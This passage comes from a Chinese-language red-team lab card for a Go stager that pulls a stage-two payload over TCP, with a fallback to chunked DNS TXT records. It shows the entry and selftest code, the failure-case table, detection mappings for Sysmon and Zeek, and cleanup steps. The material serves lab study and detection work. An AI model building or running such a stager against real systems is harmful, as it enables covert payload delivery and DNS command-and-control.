	badQuery, err := buildDNSQueryTXT(0x1235, fmt.Sprintf("s%d.%s", len(frags)+9, cfg.StageZone))
	if err != nil {
		return err
	}
	_, rcode, _, err = handleDNSQuery(badQuery, cfg.StageZone, frags)
	if err != nil || rcode != dnsRcodeNameError {
		return &cardError{3, "E_VERIFY", "unknown seq did not return NXDOMAIN"}
	}
	// 自检通过：仅记日志与 stdout 摘要，不产生任何网络与文件副作用
	log.emit(logFields{level: "INFO", event: "selftest.ok", rc: 0,
		msg: fmt.Sprintf("selftest ok: zone=%s max_stage2=%d chunks=%d no_bind=1", cfg.StageZone, cfg.MaxStage2Bytes, len(frags))})
	fmt.Printf("selftest ok: zone=%s max_stage2=%d chunks=%d no_bind=1\n", cfg.StageZone, cfg.MaxStage2Bytes, len(frags))
	return nil
}
```
条件：见卡头前提；`--selftest` 只读内存与配置，不绑定端口、不发包、不写 `<STAGE2_PATH>`；`<MAX_STAGE2_BYTES>` 最小为 1 时仍至少覆盖 1 字节载荷与单个分片。
检测/噪声：`selftest.ok` 为本程序自产事件，`stdout` 仅打印 `selftest ok: ... no_bind=1`；无独立系统遥测，不产生网络连接或文件写入。

### 15. run 编排与 main 入口

本段实现 `run` 与 `main`：按 D02 第 3.2 节依次完成命令行、JSON、环境变量与默认宏合并，校验后根据 `--selftest`、`--role` 分派到自检、服务端或客户端，把 `*cardError` 的退出码（0–4）交给 `os.Exit`；`usage` 只打印本卡与四层优先级说明。

以下代码块为第 15/15 段（入口与帮助文本）。

```go
// TCP与DNS_stager拉取.go 第 15/15 段：run 编排与 main 入口
// usage：打印本卡选项与四层配置优先级，不解析配置、不建立连接、不写文件。
func usage() {
	fmt.Print("R-C2X-70 TCP and DNS stager pull stage (lab only)\n")
	fmt.Print("  --role <client|server>  --config <path>\n")
	fmt.Print("  --staging-host <host>  --staging-port <port>  --stage-zone <zone>\n")
	fmt.Print("  --stage-connect-timeout-ms <ms>  --dns-timeout-ms <ms>\n")
	fmt.Print("  --max-stage2-bytes <n>  --stage2-path <path>  --log-level <level>\n")
	fmt.Print("  --selftest  --help\n")
	fmt.Print("priority: CLI > CSKF_* env > JSON > compile defaults; defaults: 127.0.0.1:9443 stage.lab.test\n")
}

// run：按 D02 第 3.2 节完成命令行、JSON、环境变量与默认宏合并，校验后分派自检/服务端/客户端。
// 返回进程退出码 0–4；所有受控失败经 log.fatalErr 输出单行 JSON Lines。
func run(args []string) int {
	// 先建 INFO 级日志器，确保配置解析阶段的错误也能按 D02 格式输出
	log := newLogger(defaultLogLevel, os.Stderr)
	cfg := defaultConfig()
	// 1) 命令行层：显式键写入 cliSet，后续 JSON/环境变量不覆盖
	if err := parseArgs(args, &cfg); err != nil {
		ce, _ := err.(*cardError)
		log.fatalErr(ce)
		return ce.code
	}
	if cfg.Help {
		usage()
		return 0
	}
	// 2) JSON 文件层：默认路径不存在跳过，显式路径缺失退出 1
	raw, err := loadJSONObject(cfg.ConfigPath, cfg.ConfigExplicit)
	if err != nil {
		ce, _ := err.(*cardError)
		log.fatalErr(ce)
		return ce.code
	}
	unknown := 0
	if raw != nil {
		unknown, err = applyJSON(&cfg, raw)
		if err != nil {
			ce, _ := err.(*cardError)
			log.fatalErr(ce)
			return ce.code
		}
	}
	// 3) 环境变量层与最终取值范围校验
	if err := applyEnv(&cfg); err != nil {
		ce, _ := err.(*cardError)
		log.fatalErr(ce)
		return ce.code
	}
	if err := validateConfig(&cfg); err != nil {
		ce, _ := err.(*cardError)
		log.fatalErr(ce)
		return ce.code
	}
	// 配置确定后按 <LOG_LEVEL> 重建日志器；此前错误由默认 INFO 级输出
	log = newLogger(cfg.LogLevel, os.Stderr)
	if unknown > 0 {
		// D02 第 3.1 节：未知字段可忽略，仅在 WARN 记数量，不打印字段名或值
		log.emit(logFields{level: "WARN", event: "config.unknown", rc: 0,
			msg: fmt.Sprintf("ignored %d unknown JSON fields", unknown)})
	}
	// 记录合并结果，不含源载荷、摘要原文或真实凭据
	log.emit(logFields{level: "INFO", event: "config.loaded", rc: 0,
		msg: fmt.Sprintf("config loaded: role=%s host=%s port=%d zone=%s connect_ms=%d dns_ms=%d max_stage2=%d path=%s",
			cfg.Role, cfg.StagingHost, cfg.StagingPort, cfg.StageZone, cfg.StageConnectTimeoutMs, cfg.DNSTimeoutMs, cfg.MaxStage2Bytes, cfg.Stage2Path)})
	// 自检路径不进入网络、不写文件，直接返回
	if cfg.Selftest {
		if err := runSelftest(cfg, log); err != nil {
			ce, ok := err.(*cardError)
			if !ok {
				ce = &cardError{3, "E_VERIFY", err.Error()}
			}
			log.fatalErr(ce)
			return ce.code
		}
		return 0
	}
	// 4) 按角色分派；服务端运行到信号/监听错误，客户端完成一次拉取后退出
	var runErr error
	if cfg.Role == "server" {
		runErr = runServer(cfg, log)
	} else {
		runErr = runClient(cfg, log)
	}
	if runErr != nil {
		ce, ok := runErr.(*cardError)
		if !ok {
			ce = &cardError{2, "E_INTERNAL", runErr.Error()}
		}
		log.fatalErr(ce)
		return ce.code
	}
	return 0
}

// main：程序入口；把 run 返回的 D02 退出码交给 os.Exit。
func main() {
	// 所有日志与错误分类在 run 内完成，main 只负责进程退出状态
	os.Exit(run(os.Args[1:]))
}
```
条件：见卡头前提；`--help`/`-h` 在读取配置前返回 0；`--selftest` 不进入 `runServer`/`runClient`；`--role server` 运行到 SIGINT/SIGTERM 或监听错误。
检测/噪声：`config.loaded`、`config.unknown`、`selftest.ok`、`fatal` 为本程序自产日志；`fatal` 按 D02 退出码分类输出，不写载荷、摘要原文或真实凭据。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `-h` | 打印本卡选项与四层优先级，不读配置、不建立连接、不写文件 | 0 | `E_OK` |
| `--selftest` | 只读完成四层配置合并与校验、TCP 帧往返、CRC32/SHA-256/超长反例、DNS 分片 base32 往返、缺片拒绝、TXT 报文往返与 `NXDOMAIN` 反例；`stdout` 输出 `selftest ok: ... no_bind=1` | 0 | `E_OK`（`selftest.ok`） |
| `--role client`，TCP 连接成功 | 在 `<STAGE_CONNECT_TIMEOUT_MS>` 内建连并读 `4B N + 4B CRC32 + 32B SHA-256 + N B body`，校验 CRC32 与 SHA-256 后写入 `<STAGE2_PATH>`（0600，父目录 0700），`stdout` 输出 `stage2 bytes written: N via tcp` | 0 | `E_OK`（`tcp.received`、`stage2.received`） |
| `--role client`，TCP 失败（被拒/超时/帧或校验错）但 DNS 成功 | 记 `WARN tcp.failed` 后按 `s<seq>.<STAGE_ZONE>`（`seq` 从 0 到 `total-1`）查询 TXT，base32 解码按 seq 重组、核对总长与 SHA-256，写入 `<STAGE2_PATH>`，`stdout` 输出 `... via dns` | 0 | `E_OK`（`tcp.failed`、`dns.query`、`dns.retry`、`stage2.received`） |
| DNS 首轮有缺片（网络类失败） | 每个仍缺的 seq 最多重查 3 轮（每轮一次）；某轮补齐即继续重组，记 `dns.query.failed`/`dns.retry`/`dns.retry.failed` | 成功时 0 | `E_OK` 或 `E_NET` |
| DNS 重查 3 轮后仍缺片 | 不写 `<STAGE2_PATH>`，记 `ERROR stage2.failed` 并输出 `fatal` | 2 | `E_NET` |
| TCP 与 DNS 均失败，DNS 为单次查询超时 | 不写 `<STAGE2_PATH>`，`stage2.failed` 保留 DNS 错误类 | 2 | `E_TIMEOUT` |
| DNS 分片 `totalBytes > <MAX_STAGE2_BYTES>`、TCP 声明 `N=0` 或 `N>MAX` 且两通道均因此失败 | 不写 `<STAGE2_PATH>`，在分配 body 前或解析分片元数据时拒绝 | 3 | `E_FRAME` |
| 分片语法/base32/块长/元数据不一致或整段 SHA-256 不符；TCP CRC32 或 SHA-256 不符且回退也失败 | 立即中止对应当前通道（非网络类不重查），不写文件 | 3 | `E_VERIFY` |
| `--role server`，TCP 连接到达 | `net.Listen` 接受后在 `<STAGING_PORT>` 上写一帧 `4B N + 4B CRC32 + 32B SHA-256 + N B body` 并关闭连接；只读启动时读取的 `<STAGE2_PATH>` 源载荷 | 0（服务持续运行） | `E_OK`（`server.tcp.conn`、`server.tcp.send`） |
| `--role server`，UDP 53 收到 TXT `s<seq>.<STAGE_ZONE>` | 命中 `seq < totalChunks` 回 `NOERROR` + 单条 TXT（≤255 字节分片串、TTL 60、`AA=1`、`RA=0`）；未知子域或 seq 越界回 `NXDOMAIN`；非 IN TXT 回 `NOTIMP` | 0（服务持续运行） | `E_OK` / `E_NOT_FOUND` / `E_TYPE`（`server.dns.txt`、`server.dns.nxdomain`、`server.dns.rejected`） |
| 服务端收到 SIGINT / SIGTERM | 关闭 TCP 监听与 UDP 套接字，记 `server.stop` 后退出 0 | 0 | `E_OK` |
| 未知参数、缺值、`--role` 非法、主机/域/端口/超时/上限/路径/日志级别非法、显式 `--config` 缺失、服务端源文件缺失/空/超限 | 启动前拒绝，不建立连接、不写文件 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB | 文件层拒绝，不建立连接 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符、`CSKF_*` 数值解析失败、自检反例未按预期拒绝 | 合并或自检阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 配置文件读取被拒、服务端源文件读取被拒、客户端写 `<STAGE2_PATH>`/建目录被拒 | 启动前或写文件阶段拒绝 | 4 | `E_PERM`（`fatal` / `stage2.write_failed`） |
| 绑定 `<STAGING_PORT>` 或 UDP 53 被拒（如 Linux 非特权绑定 53） | 关闭已绑定的另一侧监听并退出，提示 53 端口需 root/`CAP_NET_BIND_SERVICE` | 4 | `E_PERM`（`fatal`） |
| 非权限类绑定/收发失败、TCP 与 DNS 均不可用、源/目标 I/O 非权限错误 | 返回网络或内部错误退出码 | 2 | `E_NET` / `E_INTERNAL`（`fatal`） |

失败路径不写 `<STAGE2_PATH>`：`runClient` 只在 `pullTCP` 或 `pullDNS` 完整校验通过后调用 `writeStage2`，TCP 帧与 DNS 分片的超长检查均在分配大缓冲或写入磁盘之前完成。D02/D03/D04 口径说明：本卡实现独立的 stager 拉取帧与 TXT 分片协议，不使用 D04 的 HTTP `/register`/`/poll`/`/result` 与 `<AUTH_TOKEN>`；`session_id`/`task_id` 字段恒为空串，日志 `rc` 取 D02 第 5.1 节分类值。

## 对应检测观测

以下观测按清单行「非标准端口出站后短时新进程；DNS TXT 批量查询与分片重查；Sysmon 1/3/22；Zeek conn.log/dns.log」与库内 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 整理，并衔接 [DNS 权威服务端与 TXT/A 记录编解码](./DNS权威服务端编解码.md)、[区分 DNS NXDOMAIN 响应与未见响应](../../../DNS解析/区分 DNS NXDOMAIN 响应与未见响应.md)、[DNS 报文解析与 DNSSEC 校验边界检测映射](../../../DNS解析/DNS报文解析与DNSSEC校验边界/检测映射.md)。本卡仅做文档核对，未在实机采集事件；规则名与阈值**写卡时回填**。

- **非标准端口出站后短时新进程**：客户端 `stager` 进程（`--role client`）启动后在短时间内向 `<STAGING_HOST>:<STAGING_PORT>`（默认 `9443`，非 80/443/53 等常见端口）发起 TCP 连接，若失败再向 `<STAGING_HOST>:53` 发 UDP。Sysmon 1（ProcessCreate）可见 `Image`、`CommandLine`（含 `--role client` 与占位符参数）、`ProcessGuid`、`ProcessId`、`User`；Sysmon 3（NetworkConnect，Sysmon 12+ 默认未启用，需在配置中启用）可见 `Image`、`Protocol=tcp`、`DestinationIp`、`DestinationPort=<STAGING_PORT>`、`Initiated=true` 与稍后的 `Protocol=udp`、`DestinationPort=53`，按 `ProcessGuid` 关联到同一进程；随后的 `stage2` 写入若启用 Sysmon 11（FileCreate）可见 `TargetFilename` 以 `<STAGE2_PATH>` 结尾。服务端 `--role server` 自身也会产生 Sysmon 1 与监听套接字，应按角色与命令行区分两侧主机。对应规则名与阈值**写卡时回填**。
- **DNS TXT 批量查询与分片重查**：DNS 回退对 `s0.<STAGE_ZONE>`、`s1.<STAGE_ZONE>` … 顺序发 TXT 查询，单次超时 `<DNS_TIMEOUT_MS>`，缺片时在短时间内对同一 `s<seq>.<STAGE_ZONE>` 重复查询最多 3 轮。Zeek `dns.log` 可记录 `ts`、`uid`、`id.orig_h`、`id.orig_p`、`id.resp_h`、`id.resp_p`、`proto`、`query`、`qtype_name`（`TXT`）、`rcode_name`（`NOERROR`/`NXDOMAIN`）、`TTLs`（恒为 60）、`answers`（单条 `k=...` 分片串）与 `Z`（应答字节数）；`conn.log` 可记录 `proto=udp`、`id.resp_p=53`、`orig_bytes`/`resp_bytes`（查询约 30–40 字节、应答约 260–300 字节）以及与先前失败 TCP 连接同一 `id.orig_h` 的上下文。分片串呈现固定 `cskf|` 前缀、`seq` 从 0 单调递增、`totalChunks`/`totalBytes`/64 位十六进制摘要与 base32 无填充字符集（`A–Z2–7`、无 `=`），以及约 200–244 字节的集中长度；解析器只记录查询名不记录应答内容时会漏掉该特征，需保留权威侧或镜像侧完整应答（见 C2 检测映射第 3.4 节盲区说明）。Suricata 可用 `dns.query` 配合 pcre 匹配 `^s[0-9]+\.[a-z0-9-]+\.` 结构与 `dns.answer` 中 `k=cskf\|` 前缀（示例方向见 C2 检测映射第 2.1 节，需按自建域改写）。对应规则名与阈值**写卡时回填**。
- **Sysmon 22（DnsQuery）覆盖条件**：Sysmon 22 记录经系统 `DnsQuery` API 发出的查询（`QueryName`、`QueryStatus`、`QueryResults`、`Image`、`ProcessId`、`ProcessGuid`），见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 的事件字段说明。本卡 Go 客户端使用 `PreferGo` Resolver + 自定义 `Dial` 直接发原始 UDP 报文到 `<STAGING_HOST>:53`，**在 Windows 上通常不触发 Sysmon 22**，应以 Sysmon 1/3 与 Zeek `dns.log`/`conn.log` 为主；若按清单行改用 C++17 WinSock + `windns.lib` 的 `DnsQuery_A` 实现，或在客户端将系统 DNS 服务器指向 staging 后由系统解析器发出，则 Sysmon 22 会记录形如 `s<seq>.<STAGE_ZONE>` 的 `QueryName` 与 `Image`，可与 Sysmon 1 的 `ProcessGuid` 做进程归因。字段以目标 Windows 版本与 Sysmon manifest 为准；本卡未实机采集。
- **服务端与权威侧观测**：`--role server` 在 `<STAGING_HOST>` 同时监听 TCP `<STAGING_PORT>` 与 UDP 53，本机 `netstat`/`ss` 与 Sysmon 3 入站连接可见；Zeek `conn.log` 记录客户端到 `tcp/<STAGING_PORT>` 的短连接（应答约 `N+40` 字节）与到 `udp/53` 的多条短连接；`dns.log` 记录每条 TXT 查询及应答长度与固定 TTL 60、`NXDOMAIN` 峰值；自建权威侧 `server.dns.txt`/`server.dns.nxdomain`/`server.tcp.send` 日志可作对照。日志前提、覆盖范围与误报条件按 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 1、3.4 节核对。
- **误报与降噪**：短时进程访问非标准端口的正常软件更新、遥测与内网服务也会出现；单个 TXT 查询在 SPF/DKIM/DMARC 校验、CDN 验证与邮件基础设施中常见；固定低 TTL 与 NXDOMAIN 峰值也可能是正常解析失败。判定应联合「同一客户端先 TCP 非标准端口失败、随后顺序查询 `s0..sN.<STAGE_ZONE>` TXT 且应答含 `cskf|` 固定前缀、缺片重查同一 seq、写入等长 `<STAGE2_PATH>` 文件」的跨层证据，并按自建 `<STAGE_ZONE>` 后缀限定范围。对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1105`（Ingress Tool Transfer，从 staging 服务拉取阶段二载荷，<https://attack.mitre.org/techniques/T1105/>）与 `T1071.004`（Application Layer Protocol: DNS，以 TXT 分片承载拉取数据，<https://attack.mitre.org/techniques/T1071.004/>）；库内检测映射见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)。库内该卡专属的成品检测规则与规则名**写卡时回填**。

## 清理与回滚

- 停止服务：服务端前台按 Ctrl+C 或发送 `SIGTERM`，程序关闭 TCP 监听与 UDP 53 套接字、记 `server.stop` 后退出 0；确认无残留进程（Linux `ps`、Windows `tasklist`），不触碰系统 DNS 服务或第三方进程。
- 删除产物与测试文件：删除编译产物 `stager-lab`（Windows 为 `stager-lab.exe`），删除客户端写出的 `<STAGE2_PATH>`（默认 `./out/stage2.bin`）及其父目录（若为空）、服务端测试源文件、临时 `cskf.json` 与重定向的 `stderr` 日志；确认仓库内只保留本卡 Markdown，不含二进制、日志、载荷与真实凭据。
- 恢复端口与权限状态：若为 Linux 非特权靶场给二进制设置过 `CAP_NET_BIND_SERVICE` 或使用 root 启动，停止后移除该 capability 或退出特权 shell；若在靶场防火墙/网络命名空间中放通过 UDP 53 与 `<STAGING_PORT>`，删除对应放通规则或销毁命名空间，确认端口不再监听（`ss -lunp | grep :53`、`ss -ltnp | grep :<STAGING_PORT>` 无本程序条目）。
- 清除环境变量：Bash `unset CSKF_CONFIG CSKF_STAGING_HOST CSKF_STAGING_PORT CSKF_STAGE_ZONE CSKF_STAGE_CONNECT_TIMEOUT_MS CSKF_DNS_TIMEOUT_MS CSKF_MAX_STAGE2_BYTES CSKF_STAGE2_PATH CSKF_LOG_LEVEL`；PowerShell 用 `Remove-Item Env:CSKF_*` 按实际设置项逐个删除；新开会话复验 `CSKF_*` 为空。
- 复验静默路径：无监听时 `--role client` 应先 TCP 失败（`tcp.failed`）再 DNS 失败（`stage2.failed`），退出 2（`E_NET` 或 `E_TIMEOUT`），不生成 `<STAGE2_PATH>`；`./stager-lab --selftest` 退出 0 且不产生监听与文件；`--help` 退出 0；库内相对链接逐条可打开，测试前已有的 DNS/防火墙配置保持原状。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡卡头 7 字段、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层配置注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-70 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（目录导航；本次按限制只写卡文件，未改 README 与交接表）。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封字段与短码口径；本卡为独立 stager 拉取帧与 TXT 分片协议，未复用 HTTP 信封。
- [DNS 权威服务端与 TXT/A 记录编解码](./DNS权威服务端编解码.md)：同目录 DNS 权威侧 TXT 分片与固定 TTL 的对照卡。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[区分 DNS NXDOMAIN 响应与未见响应](../../../DNS解析/区分 DNS NXDOMAIN 响应与未见响应.md)、[DNS 报文解析与 DNSSEC 校验边界检测映射](../../../DNS解析/DNS报文解析与DNSSEC校验边界/检测映射.md)、[用 Zeek uid 回查同一连接的 DNS 事务](../../../DNS解析/用 Zeek uid 回查同一连接的 DNS 事务.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：检测观测与清理衔接资料，仅作相对链接，未复制其内容。

### 官方文档与标准

| 来源 | URL | 版本 / 核对内容 |
| --- | --- | --- |
| RFC 1035（Domain Names - Implementation and Specification） | <https://www.rfc-editor.org/rfc/rfc1035> | §2.3.4、§3.1、§3.3.14：域名 ≤255 字节、标签长度前缀编码、TXT 单 character-string ≤255 字节、UDP 报文 512 字节基线与 TTL 语义 |
| RFC 4648（The Base16, Base32, and Base64 Data Encodings） | <https://www.rfc-editor.org/rfc/rfc4648> | §6：base32 字母表 `A–Z2–7` 与无填充编码口径 |
| RFC 9293（Transmission Control Protocol） | <https://www.rfc-editor.org/rfc/rfc9293> | TCP 连接建立/关闭与字节流语义（STD 7；本卡 TCP 帧依赖字节流 `io.ReadFull` 读满定长字段） |
| Go Documentation：`net`、`net.Resolver` | <https://pkg.go.dev/net>、<https://pkg.go.dev/net#Resolver> | `Dialer` 超时、`Resolver.PreferGo`/`StrictErrors`/`Dial`、`LookupTXT` 行为 |
| Go Documentation：`crypto/sha256`、`hash/crc32`、`encoding/base32`、`encoding/binary`、`encoding/json` | <https://pkg.go.dev/crypto/sha256>、<https://pkg.go.dev/hash/crc32>、<https://pkg.go.dev/encoding/base32>、<https://pkg.go.dev/encoding/binary>、<https://pkg.go.dev/encoding/json> | Go 1.21+ 标准库 API：`sha256.Sum256`、`crc32.ChecksumIEEE`、`WithPadding(base32.NoPadding)`、`BigEndian`、`Decoder.Token` |
| Microsoft Learn：Sysmon 事件 / Sysinternals Sysmon | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events>、<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 ID 1（ProcessCreate）、3（NetworkConnect）、11（FileCreate）、22（DnsQuery）字段与启用条件 |
| MITRE ATT&CK：T1105 | <https://attack.mitre.org/techniques/T1105/> | Ingress Tool Transfer（拉取阶段二载荷） |
| MITRE ATT&CK：T1071.004 | <https://attack.mitre.org/techniques/T1071.004/> | Application Layer Protocol: DNS（命令与控制） |

### 许可

本卡正文与 Go 源码为项目原创内容，采用 MIT 许可（项目补写）。RFC 归 IETF、MITRE ATT&CK 归 The MITRE Corporation、Go 与 Sysmon 文档归各自发布方，仅作出处标注，未复制其正文或代码。示例中的时间戳、会话/任务占位、端口、域名、分片序号与字节数均为虚构或运行时派生；文中不含真实 C2 地址、凭据、令牌与密钥。
取得日期：2026-12-23。
